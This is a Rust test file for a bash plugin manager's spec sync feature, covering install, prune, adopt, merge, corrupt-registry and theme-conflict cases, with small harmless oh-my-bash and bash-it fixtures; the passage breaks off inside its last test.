use super::*;
use crate::test_support::PROCESS_STATE_LOCK;
use std::fs;
use std::path::{Path, PathBuf};

struct EnvGuard {
    name: &'static str,
    previous: Option<std::ffi::OsString>,
}

impl EnvGuard {
    fn set(name: &'static str, value: &str) -> Self {
        let previous = std::env::var_os(name);
        std::env::set_var(name, value);
        Self { name, previous }
    }
}

impl Drop for EnvGuard {
    fn drop(&mut self) {
        match &self.previous {
            Some(value) => std::env::set_var(self.name, value),
            None => std::env::remove_var(self.name),
        }
    }
}

fn unique_temp_dir(label: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!(
        "niu-sync-{}-{}-{}",
        label,
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    fs::create_dir_all(&dir).unwrap();
    dir
}

struct Sandbox {
    _home: EnvGuard,
    _userprofile: EnvGuard,
    _sources: EnvGuard,
    _spec: EnvGuard,
    temp: PathBuf,
}

fn sandbox(label: &str) -> Sandbox {
    let temp = unique_temp_dir(label);
    let home = temp.join("home");
    fs::create_dir_all(&home).unwrap();
    Sandbox {
        _home: EnvGuard::set("HOME", &home.to_string_lossy()),
        _userprofile: EnvGuard::set("USERPROFILE", &home.to_string_lossy()),
        _sources: EnvGuard::set(
            "NIU_PLUGIN_SOURCES_ROOT",
            &temp.join("sources").to_string_lossy(),
        ),
        _spec: EnvGuard::set(
            "NIU_PLUGIN_SPEC",
            &home.join(".niubash/plugins.json").to_string_lossy(),
        ),
        temp,
    }
}

fn write_omb_fixture(root: &Path) {
    fs::create_dir_all(root.join("themes/agnoster")).unwrap();
    fs::create_dir_all(root.join("plugins/git")).unwrap();
    fs::create_dir_all(root.join("plugins/npm")).unwrap();
    fs::write(
        root.join("oh-my-bash.sh"),
        "#!/usr/bin/env bash\ncase $- in *i*) ;; *) return;; esac\n",
    )
    .unwrap();
    fs::write(
        root.join("themes/agnoster/agnoster.theme.sh"),
        "PS1='agnoster> '\n",
    )
    .unwrap();
    fs::write(
        root.join("plugins/git/git.plugin.sh"),
        "alias gg='git status'\n",
    )
    .unwrap();
    fs::write(
        root.join("plugins/npm/npm.plugin.sh"),
        "alias ni='npm install'\n",
    )
    .unwrap();
}

fn write_wild_fixture(root: &Path) {
    fs::write(root.join("pre.sh"), "pre_fun() { echo pre; }\n").unwrap();
}

/// The niubash#168 shape: the SAME theme name shipped by BOTH frameworks
/// (powerbash10k lives in oh-my-bash and bash-it; the fixtures use
/// `demox`, the journey's shared name).
fn write_bash_it_shared_theme_fixture(root: &Path) {
    fs::create_dir_all(root.join("lib")).unwrap();
    fs::create_dir_all(root.join("themes/demox")).unwrap();
    fs::write(
        root.join("bash_it.sh"),
        "#!/usr/bin/env bash\nfor _f in \"$BASH_IT/enabled\"/*.bash; do [ -r \"$_f\" ] && . \"$_f\"; done\nunset _f\n",
    )
    .unwrap();
    fs::write(root.join("lib/composure.bash"), "# composure\n").unwrap();
    fs::write(
        root.join("themes/demox/demox.theme.bash"),
        "PS1='demox-bit> '\n",
    )
    .unwrap();
}

fn write_omb_shared_theme_fixture(root: &Path) {
    fs::create_dir_all(root.join("themes/demox")).unwrap();
    fs::write(
        root.join("oh-my-bash.sh"),
        "#!/usr/bin/env bash\ncase $- in *i*) ;; *) return;; esac\n",
    )
    .unwrap();
    fs::write(
        root.join("themes/demox/demox.theme.sh"),
        "omb_theme_demox() { PS1='demox-omb> '; }\nomb_theme_demox\n",
    )
    .unwrap();
}

fn rc_text() -> String {
    fs::read_to_string(assets::rc_file()).unwrap_or_default()
}

/// The generated loader's full text in the sandbox.
fn loader_text() -> String {
    crate::plugins::loader::read_loader_text().unwrap_or_default()
}

fn loader_section(id: &str) -> String {
    crate::plugins::loader::parse_sections(&loader_text())
        .into_iter()
        .find(|section| section.id == id)
        .map(|section| section.body)
        .unwrap_or_default()
}

fn spec_sources() -> Vec<SpecSource> {
    spec::load_spec().unwrap().unwrap_or_default().sources
}

#[test]
fn sync_installs_declared_sources_and_materializes_idempotently() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("omb-holder");
    let origin = holder.join("oh-my-fixture");
    fs::create_dir_all(&origin).unwrap();
    write_omb_fixture(&origin);
    let box_ = sandbox("omb-idempotent");

    // Hand-written spec: declare the local tree with two plugins and a
    // theme. Target is a path (offline), ref left out.
    spec::save_spec(&PluginSpec {
        schema: Some(spec::PLUGIN_SPEC_SCHEMA.to_string()),
        sources: vec![SpecSource {
            target: origin.to_string_lossy().into_owned(),
            id: Some("oh-my-bash".to_string()),
            kind: None,
            ref_name: None,
            theme: Some("agnoster".to_string()),
            enable: vec!["git".to_string(), "npm".to_string()],
        }],
    })
    .unwrap();

    // Sync 1: installs AND materializes in the same pass — there is
    // no trust step (niubash#647); the spec selection lands in the
    // generated loader immediately (the rc stays untouched —
    // niubash#359).
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(report.rows.len(), 1, "{:?}", report.rows);
    assert_eq!(report.rows[0].action, "activated", "{:?}", report.rows);
    let loader = loader_section("oh-my-bash");
    assert!(loader.contains("OSH_THEME='agnoster'"), "{loader}");
    assert!(loader.contains("plugins=('git' 'npm')"), "{loader}");
    assert!(!report.clean, "{:?}", report);
    assert!(rc_text().is_empty(), "the rc is never written");

    // Sync 2 (idempotency, pinned by integration too): byte-identical
    // loader, unchanged rows, clean report.
    let before = loader_text();
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(report.rows[0].action, "unchanged", "{:?}", report.rows);
    assert_eq!(loader_text(), before, "loader must be byte-identical");
    assert!(report.clean, "{:?}", report);
    assert!(rc_text().is_empty(), "still no rc");

    // Removing an entry from the spec drops it from the loader section,
    // and hand-added entries survive: simulate a hand edit by adding
    // 'g2' directly to the loader array, then syncing after removing
    // npm.
    let hand = before.replace("plugins=('git' 'npm')", "plugins=('git' 'npm' 'g2')");
    fs::write(crate::plugins::loader::loader_path(), &hand).unwrap();
    let mut next_spec = spec::load_spec().unwrap().unwrap();
    next_spec.sources[0].enable.retain(|name| name != "npm");
    spec::save_spec(&next_spec).unwrap();
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(report.rows[0].action, "activated", "{:?}", report.rows);
    let loader = loader_section("oh-my-bash");
    assert!(
        loader.contains("plugins=('git' 'g2')"),
        "spec-removed npm is dropped, hand-added g2 survives: {loader}"
    );
    assert!(loader.contains("OSH_THEME='agnoster'"), "{loader}");
    assert!(rc_text().is_empty(), "the rc was never written");

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

#[test]
fn sync_undeclared_sources_are_suggested_then_pruned() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("prune-holder");
    let origin = holder.join("wildy");
    fs::create_dir_all(&origin).unwrap();
    write_wild_fixture(&origin);
    let box_ = sandbox("prune");

    // Imperative install (no spec): legacy mode reports undeclared.
    sources::add_source(SourceInstallRequest {
        adapter: None,
        origin: origin.to_string_lossy().into_owned(),
        ref_name: None,
        commit: None,
        expected_checksum: None,
        id: None,
        entry: None,
        // Explicit (non-startup) install: the default verb budget
        // (a local copy never reaches the git transport, wt71).
        fetch_budget: None,
        credential_guard: false,
    })
    .unwrap();
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(!report.spec_present, "{:?}", report);
    assert_eq!(report.undeclared, ["wildy"], "{:?}", report);

    // An empty spec exists → same suggestion, no auto-delete.
    spec::save_spec(&PluginSpec::default()).unwrap();
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(report.spec_present, "{:?}", report);
    assert_eq!(report.undeclared, ["wildy"], "{:?}", report);
    assert!(
        box_.temp.join("sources/wildy/pre.sh").is_file(),
        "undeclared trees are never auto-deleted"
    );

    // --prune is the explicit confirm.
    let report = sync_spec(SyncOptions {
        prune: true,
        ..SyncOptions::default()
    })
    .unwrap();
    assert!(report.undeclared.is_empty(), "{:?}", report);
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.id == "wildy" && row.action == "removed"),
        "{:?}",
        report.rows
    );
    assert!(!box_.temp.join("sources/wildy").exists());
    assert!(read_source_registry().is_empty());

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

#[test]
fn spec_declared_source_removal_drops_the_block_and_keeps_the_tree() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("drop-holder");
    let origin = holder.join("oh-my-fixture");
    fs::create_dir_all(&origin).unwrap();
    write_omb_fixture(&origin);
    let box_ = sandbox("drop");

    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![SpecSource {
            target: origin.to_string_lossy().into_owned(),
            id: Some("oh-my-bash".to_string()),
            kind: None,
            ref_name: None,
            theme: None,
            enable: vec!["git".to_string()],
        }],
    })
    .unwrap();
    sync_spec(SyncOptions::default()).unwrap();
    sync_spec(SyncOptions::default()).unwrap();
    assert!(
        loader_section("oh-my-bash").contains("plugins=('git')"),
        "{}",
        loader_text()
    );

    // Remove the declaration → sync drops the activation (from the
    // loader), keeps tree, keeps rc untouched.
    spec::save_spec(&PluginSpec::default()).unwrap();
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.id == "oh-my-bash" && row.action == "deactivated"),
        "{:?}",
        report.rows
    );
    assert!(!loader_text().contains("plugins="), "{}", loader_text());
    assert!(rc_text().is_empty(), "the rc was never written");
    assert!(
        box_.temp.join("sources/oh-my-bash/oh-my-bash.sh").is_file(),
        "tree kept"
    );

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

#[test]
fn sync_binds_derived_ids_back_into_the_spec() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("bind-holder");
    let origin = holder.join("prelib");
    fs::create_dir_all(&origin).unwrap();
    write_wild_fixture(&origin);
    let box_ = sandbox("bind");

    // No explicit id: the install derives one; sync persists it.
    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![SpecSource {
            target: origin.to_string_lossy().into_owned(),
            id: None,
            kind: None,
            ref_name: None,
            theme: None,
            enable: vec!["pre.sh".to_string()],
        }],
    })
    .unwrap();
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(report.rows[0].id, "prelib", "{:?}", report.rows);
    let sources = spec_sources();
    assert_eq!(sources[0].id.as_deref(), Some("prelib"), "{sources:?}");

    // A second sync matches the bound id (no reinstall attempt).
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        report.rows.iter().all(|row| row.action != "failed"),
        "{:?}",
        report.rows
    );
    assert_eq!(read_source_registry().len(), 1);

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

#[test]
fn missing_spec_reports_legacy_mode() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let box_ = sandbox("legacy");
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(!report.spec_present);
    assert!(report.rows.is_empty());
    let _ = fs::remove_dir_all(&box_.temp);
}

/// The 1.3.1 adoption contract (F2): `--adopt` declares installed
/// sources by snapshotting the LIVE selection (the wizard's theme block
/// plus whatever is enabled) — the adopted spec round-trips, meaning a
/// plain sync afterwards is a byte-stable no-op.
#[test]
fn adopt_snapshots_live_selection_and_round_trips() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("adopt-holder");
    let origin = holder.join("oh-my-fixture");
    fs::create_dir_all(&origin).unwrap();
    write_omb_fixture(&origin);
    let box_ = sandbox("adopt");

    // The wizard-shaped imperative state: installed + a live
    // managed block (theme pick + one enabled plugin), NO spec.
    sources::add_source(SourceInstallRequest {
        origin: origin.to_string_lossy().into_owned(),
        ..Default::default()
    })
    .unwrap();
    let block = assets::build_theme_block("oh-my-bash", "agnoster").expect("theme block");
    let with_plugin = block.replacen(
        "OSH_THEME='agnoster'\n",
        "OSH_THEME='agnoster'\nplugins=('git')\n",
        1,
    );
    fs::write(assets::rc_file(), &with_plugin).unwrap();

    // --adopt declares it with the snapshot.
    let report = sync_spec(SyncOptions {
        adopt: true,
        ..SyncOptions::default()
    })
    .unwrap();
    assert_eq!(report.adopted, ["oh-my-bash"], "{:?}", report);
    assert!(report.spec_present, "{:?}", report);
    assert!(report.undeclared.is_empty(), "{:?}", report);
    let declared = spec_sources();
    assert_eq!(declared.len(), 1, "{declared:?}");
    assert_eq!(
        declared[0].target,
        origin.to_string_lossy(),
        "the recorded origin is the target"
    );
    assert_eq!(declared[0].id.as_deref(), Some("oh-my-bash"));
    assert_eq!(declared[0].theme.as_deref(), Some("agnoster"));
    assert_eq!(declared[0].enable, ["git"], "{declared:?}");
    // The adopt run itself materializes the LOADER from the snapshot
    // without disturbing the legacy block.
    assert_eq!(rc_text(), with_plugin, "the live block is byte-stable");
    assert!(
        loader_section("oh-my-bash").contains("plugins=('git')")
            && loader_section("oh-my-bash").contains("OSH_THEME='agnoster'"),
        "{}",
        loader_text()
    );

    // Round-trip: a plain sync is a no-op — clean report, byte-identical
    // rc, loader, spec, and registry (spec_enabled/spec_theme included).
    let spec_text = fs::read_to_string(spec::spec_path()).unwrap();
    let registry_text = fs::read_to_string(sources::sources_root().join("registry.json")).unwrap();
    let loader_before = loader_text();
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(report.clean, "{:?}", report);
    assert_eq!(rc_text(), with_plugin, "rc byte-identical after plain sync");
    assert_eq!(
        loader_text(),
        loader_before,
        "loader byte-identical after plain sync"
    );
    assert_eq!(
        fs::read_to_string(spec::spec_path()).unwrap(),
        spec_text,
        "spec byte-identical after plain sync"
    );
    assert_eq!(
        fs::read_to_string(sources::sources_root().join("registry.json")).unwrap(),
        registry_text,
        "registry byte-identical after plain sync"
    );

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// Imperative installs (the 1.3.0 wizard's bash-completion state)
/// adopt too: the declaration lands, and plain syncs churn nothing
/// (nothing is enabled, so nothing materializes — there is no trust
/// gate to wait behind, niubash#647).
#[test]
fn adopt_declares_sources_and_plain_syncs_churn_nothing() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("adopt-undeclared");
    let origin = holder.join("wildy");
    fs::create_dir_all(&origin).unwrap();
    write_wild_fixture(&origin);
    let box_ = sandbox("adopt-undeclared");

    sources::add_source(SourceInstallRequest {
        origin: origin.to_string_lossy().into_owned(),
        ..Default::default()
    })
    .unwrap();
    let report = sync_spec(SyncOptions {
        adopt: true,
        ..SyncOptions::default()
    })
    .unwrap();
    assert_eq!(report.adopted, ["wildy"], "{:?}", report);
    let declared = spec_sources();
    assert_eq!(declared[0].id.as_deref(), Some("wildy"));
    assert!(declared[0].enable.is_empty(), "nothing live to snapshot");
    assert!(declared[0].theme.is_none());
    assert!(rc_text().is_empty(), "the rc is never written");

    // Plain sync: an "unchanged" row (nothing enabled, nothing to
    // materialize), and the rc and the registry do not move.
    let registry_text = fs::read_to_string(sources::sources_root().join("registry.json")).unwrap();
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.id == "wildy" && row.action == "unchanged"),
        "{:?}",
        report.rows
    );
    assert!(
        loader_section("wildy").is_empty(),
        "nothing enabled, no section"
    );
    assert!(rc_text().is_empty());
    assert_eq!(
        fs::read_to_string(sources::sources_root().join("registry.json")).unwrap(),
        registry_text,
        "registry byte-stable across plain syncs"
    );

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// One source declared under two spellings (the catalog id and a path,
/// the exact `niu plugin add` double the 1.3.0 advice invited): sync
/// keeps the first declaration and merges the rest — diverging enable
/// lists would otherwise flip the rc on every sync.
#[test]
fn duplicate_declarations_of_one_source_merge() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("merge-holder");
    let origin = holder.join("oh-my-fixture");
    fs::create_dir_all(&origin).unwrap();
    write_omb_fixture(&origin);
    let box_ = sandbox("merge");

    sources::add_source(SourceInstallRequest {
        origin: origin.to_string_lossy().into_owned(),
        ..Default::default()
    })
    .unwrap();
    let alt = origin.to_string_lossy().replace('\\', "/");
    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![
            SpecSource {
                target: origin.to_string_lossy().into_owned(),
                id: Some("oh-my-bash".to_string()),
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec!["git".to_string()],
            },
            SpecSource {
                target: alt,
                id: None,
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec!["npm".to_string()],
            },
        ],
    })
    .unwrap();

    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.action == "merged" && row.id == "oh-my-bash"),
        "{:?}",
        report.rows
    );
    let declared = spec_sources();
    assert_eq!(declared.len(), 1, "duplicate dropped: {declared:?}");
    assert_eq!(declared[0].enable, ["git"], "the first declaration wins");

    // The healed spec is stable: the next sync is a clean no-op.
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(report.clean, "{:?}", report);
    assert_eq!(spec_sources().len(), 1);

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// niubash#178: a registry that fails to parse (one bad fragment among
/// good pinned records) must never be silently rewritten by sync — the read
/// gives an empty view, and a rewrite from that view would drop every
/// persisted record. Sync's registry write is refused (a
/// `failed` row, no data loss), the corrupt file survives byte-for-byte,
/// and a human repair re-enables the normal sync.
#[test]
fn sync_never_rewrites_a_corrupt_registry() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("corrupt-holder");
    let origin = holder.join("wildy");
    fs::create_dir_all(&origin).unwrap();
    write_wild_fixture(&origin);
    let box_ = sandbox("corrupt-registry");
    let root = box_.temp.join("sources");

    // A registry with one healthy pinned record plus one unparsable
    // entry (the issue's shape).
    let mut corrupt_text = format!(
        concat!(
            "{{\n",
            "  \"schema\": \"niubash:plugin-source-registry@0.3.0\",\n",
            "  \"sources\": [\n",
            "    {{\n",
            "      \"id\": \"wildy\",\n",
            "      \"adapter\": \"file\",\n",
            "      \"url\": \"{}\",\n",
            "      \"ref\": \"local\",\n",
            "      \"version\": \"git-abc123\",\n",
            "      \"path\": \"{}\",\n",
            "      \"license\": \"MIT\",\n",
            "      \"installed_at\": \"1700000000\",\n",
            "      \"commit_sha\": \"abc123def456\"\n",
            "    }}\n",
            "  ]\n",
            "}}\n",
        ),
        origin.to_string_lossy().replace('\\', "/"),
        root.join("wildy").to_string_lossy().replace('\\', "/"),
    );
    corrupt_text.push_str("\n{\"id\": \"broken-entry\", this is not json\n");
    fs::create_dir_all(&root).unwrap();
    let registry_path = root.join("registry.json");
    fs::write(&registry_path, &corrupt_text).unwrap();

    // The spec declares the pinned source; sync cannot see it (the
    // parse fails) and tries to install — the registry write on that
    // path must be refused, not silently rewritten.
    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![SpecSource {
            target: origin.to_string_lossy().into_owned(),
            id: None,
            kind: None,
            ref_name: None,
            theme: None,
            enable: vec!["pre.sh".to_string()],
        }],
    })
    .unwrap();
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.action == "failed" && row.detail.contains("fails to parse")),
        "sync must refuse loudly, never rewrite: {:?}",
        report.rows
    );
    assert_eq!(
        fs::read_to_string(&registry_path).unwrap(),
        corrupt_text,
        "the corrupt registry (bad fragment + commit pin) must survive sync"
    );
    assert!(
        root.join("registry.json.corrupt").is_file(),
        "sidecar snapshot"
    );

    // Consent = a human repairs the file. The next sync proceeds
    // normally (adopts the record) and the registry parses.
    let repaired = corrupt_text
        .split_once("\n{\"id\": \"broken-entry\"")
        .expect("the corrupt entry is present")
        .0
        .to_string();
    assert!(repaired.contains("commit_sha"), "{repaired}");
    fs::write(&registry_path, &repaired).unwrap();
    // The pinned record points at a tree that was never fetched (the
    // first sync refused before promotion), so restore it where the
    // record says it lives — then the repaired sync can adopt and
    // activate it.
    fs::create_dir_all(root.join("wildy")).unwrap();
    write_wild_fixture(&root.join("wildy"));
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.id == "wildy" && row.action == "activated"),
        "post-repair sync adopts the pinned record and activates normally: {:?}",
        report.rows
    );
    assert!(sources::registry_corruption().is_none());

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// niubash#168 (P0): the theme pick moved to oh-my-bash — the wizard's
/// rc write (G2-routed) — but the spec still carries bash-it's era-1
/// claim on the SAME shared name, so every sync re-materialized the
/// bash-it block and reverted the user's theme. The invariant: a pick
/// written to the rc + spec is the user's latest expressed choice; sync
/// reconciles a stale claim toward the rc's live state (keeps the
/// working OSH block, clears the stale claim, drops the theme-only
/// loser's activation) and then stays there byte-stably.
#[test]
fn stale_theme_claim_reconciles_toward_the_rc_and_stays_there() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("claim-holder");
    let bit_origin = holder.join("bit");
    let omb_origin = holder.join("omb");
    fs::create_dir_all(&bit_origin).unwrap();
    fs::create_dir_all(&omb_origin).unwrap();
    write_bash_it_shared_theme_fixture(&bit_origin);
    write_omb_shared_theme_fixture(&omb_origin);
    let box_ = sandbox("claim-reconcile");

    // Era 1 (full-collection era): bash-it registered first, the theme
    // recorded under it. Sync materializes its block and locks it.
    sources::add_source(SourceInstallRequest {
        origin: bit_origin.to_string_lossy().into_owned(),
        ..Default::default()
    })
    .unwrap();
    sources::add_source(SourceInstallRequest {
        origin: omb_origin.to_string_lossy().into_owned(),
        ..Default::default()
    })
    .unwrap();
    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![SpecSource {
            target: bit_origin.to_string_lossy().into_owned(),
            id: Some("bash-it".to_string()),
            kind: None,
            ref_name: None,
            theme: Some("demox".to_string()),
            enable: vec![],
        }],
    })
    .unwrap();
    sync_spec(SyncOptions::default()).unwrap();
    assert!(
        loader_section("bash-it").contains("BASH_IT_THEME='demox'"),
        "{}",
        loader_text()
    );

    // Era 2 (the wizard pick): the rc is wholesale-rewritten to the
    // oh-my-bash block only, and the spec gains the omb entry (the
    // adopt snapshot) while bash-it's stale claim survives — the exact
    // state a 1.3.x (write-era) wizard run leaves behind. The loader
    // from the era-1 sync is gone with it: a write-era machine never
    // had one.
    let wizard_block = assets::build_theme_block("oh-my-bash", "demox").expect("theme block");
    let wizard_rc = format!("# wizard rc\n\n{wizard_block}\n");
    fs::write(assets::rc_file(), &wizard_rc).unwrap();
    fs::remove_file(crate::plugins::loader::loader_path()).unwrap();
    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![
            SpecSource {
                target: bit_origin.to_string_lossy().into_owned(),
                id: Some("bash-it".to_string()),
                kind: None,
                ref_name: None,
                theme: Some("demox".to_string()),
                enable: vec![],
            },
            SpecSource {
                target: omb_origin.to_string_lossy().into_owned(),
                id: Some("oh-my-bash".to_string()),
                kind: None,
                ref_name: None,
                theme: Some("demox".to_string()),
                enable: vec![],
            },
        ],
    })
    .unwrap();

    // Source #1: sync reconciles toward the rc — the OSH block stays
    // byte-identical, the stale bash-it claim is cleared, and the
    // theme-only bash-it activation is NOT re-created.
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.id == "bash-it" && row.action == "reconciled"),
        "{:?}",
        report.rows
    );
    assert_eq!(rc_text(), wizard_rc, "the working theme block never flips");
    assert!(
        loader_section("oh-my-bash").contains("OSH_THEME='demox'"),
        "{}",
        loader_text()
    );
    assert!(
        !loader_text().contains("BASH_IT_THEME"),
        "the stale claim must not re-materialize: {}",
        loader_text()
    );
    // The spec is updated (the stale claim is gone, the pick is pinned).
    let declared = spec_sources();
    assert!(
        declared
            .iter()
            .all(|entry| entry.id.as_deref() != Some("bash-it")),
        "theme-only loser declaration dropped: {declared:?}"
    );
    assert_eq!(declared.len(), 1, "{declared:?}");
    assert_eq!(declared[0].id.as_deref(), Some("oh-my-bash"));
    assert_eq!(declared[0].theme.as_deref(), Some("demox"));

    // Source #2: byte-stable, nothing left to do.
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        report.rows.iter().all(|row| row.action == "unchanged"),
        "{:?}",
        report.rows
    );
    assert_eq!(rc_text(), wizard_rc, "rc byte-stable across sources");
    let loader_before = loader_text();
    sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(loader_text(), loader_before, "loader byte-stable too");

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// Same-name theme claims pinned in the spec with nothing live yet: the
/// exclusive owner is deterministic — oh-my-bash, niu's primary external
/// framework (the spec-layer twin of the wt61 G2 gallery rank) — and the
/// other framework's theme-only declaration does not materialize a
/// competing block.
#[test]
fn same_name_claims_pin_to_the_primary_framework_before_anything_is_live() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("pin-holder");
    let bit_origin = holder.join("bit");
    let omb_origin = holder.join("omb");
    fs::create_dir_all(&bit_origin).unwrap();
    fs::create_dir_all(&omb_origin).unwrap();
    write_bash_it_shared_theme_fixture(&bit_origin);
    write_omb_shared_theme_fixture(&omb_origin);
    let box_ = sandbox("claim-pin");

    sources::add_source(SourceInstallRequest {
        origin: bit_origin.to_string_lossy().into_owned(),
        ..Default::default()
    })
    .unwrap();
    sources::add_source(SourceInstallRequest {
        origin: omb_origin.to_string_lossy().into_owned(),
        ..Default::default()
    })
    .unwrap();
    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![
            SpecSource {
                target: bit_origin.to_string_lossy().into_owned(),
                id: Some("bash-it".to_string()),
                kind: None,
                ref_name: None,
                theme: Some("demox".to_string()),
                enable: vec![],
            },
            SpecSource {
                target: omb_origin.to_string_lossy().into_owned(),
                id: Some("oh-my-bash".to_string()),
                kind: None,
                ref_name: None,
                theme: Some("demox".to_string()),
                enable: vec![],
            },
        ],
    })
    .unwrap();

    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.id == "bash-it" && row.action == "reconciled"),
        "{:?}",
        report.rows
    );
    let loader = loader_text();
    assert!(loader.contains("OSH_THEME='demox'"), "{loader}");
    assert!(!loader.contains("BASH_IT_THEME"), "{loader}");
    assert!(rc_text().is_empty(), "the rc was never written");
    let declared = spec_sources();
    assert_eq!(
        declared
            .iter()
            .find(|entry| entry.id.as_deref() == Some("oh-my-bash"))
            .and_then(|entry| entry.theme.as_deref()),
        Some("demox"),
        "the primary framework keeps the claim: {declared:?}"
    );

    // Stable across a second sync.
    let before = loader_text();
    sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(loader_text(), before);

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// The defaults-as-floor claim model yields to a claimed theme
/// (niubash#168): a declared-but-selection-less source does not
/// (re)create its loader-only block when another declared source owns
/// the theme — the framework would load on top of the pick and revert
/// it. A block that already exists is left byte-stable.
#[test]
fn floor_does_not_resurrect_a_framework_over_a_claimed_theme() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("floor-holder");
    let bit_origin = holder.join("bit");
    let omb_origin = holder.join("omb");
    fs::create_dir_all(&bit_origin).unwrap();
    fs::create_dir_all(&omb_origin).unwrap();
    write_bash_it_shared_theme_fixture(&bit_origin);
    write_omb_shared_theme_fixture(&omb_origin);
    let box_ = sandbox("floor-yield");

    sources::add_source(SourceInstallRequest {
        origin: bit_origin.to_string_lossy().into_owned(),
        ..Default::default()
    })
    .unwrap();
    sources::add_source(SourceInstallRequest {
        origin: omb_origin.to_string_lossy().into_owned(),
        ..Default::default()
    })
    .unwrap();

    // The post-pick state: oh-my-bash owns the theme (rc block + spec
    // claim); bash-it stays declared but selection-less (no claim, no
    // block — the wizard's rc write removed it).
    let wizard_block = assets::build_theme_block("oh-my-bash", "demox").expect("theme block");
    let wizard_rc = format!("# wizard rc\n\n{wizard_block}\n");
    fs::write(assets::rc_file(), &wizard_rc).unwrap();
    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![
            SpecSource {
                target: bit_origin.to_string_lossy().into_owned(),
                id: Some("bash-it".to_string()),
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec![],
            },
            SpecSource {
                target: omb_origin.to_string_lossy().into_owned(),
                id: Some("oh-my-bash".to_string()),
                kind: None,
                ref_name: None,
                theme: Some("demox".to_string()),
                enable: vec![],
            },
        ],
    })
    .unwrap();

    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        report
            .rows
            .iter()
            .all(|row| !(row.id == "bash-it" && row.action == "activated")),
        "the floor must not resurrect bash-it over the claimed theme: {:?}",
        report.rows
    );
    let loader = loader_text();
    assert!(loader.contains("OSH_THEME='demox'"), "{loader}");
    assert!(
        !loader.contains("BASH_IT"),
        "no bash-it loader section over the claimed theme: {loader}"
    );
    assert_eq!(rc_text(), wizard_rc, "the rc was never rewritten");

    // Byte-stable across sources.
    let loader_before = loader_text();
    sync_spec(SyncOptions::default()).unwrap();
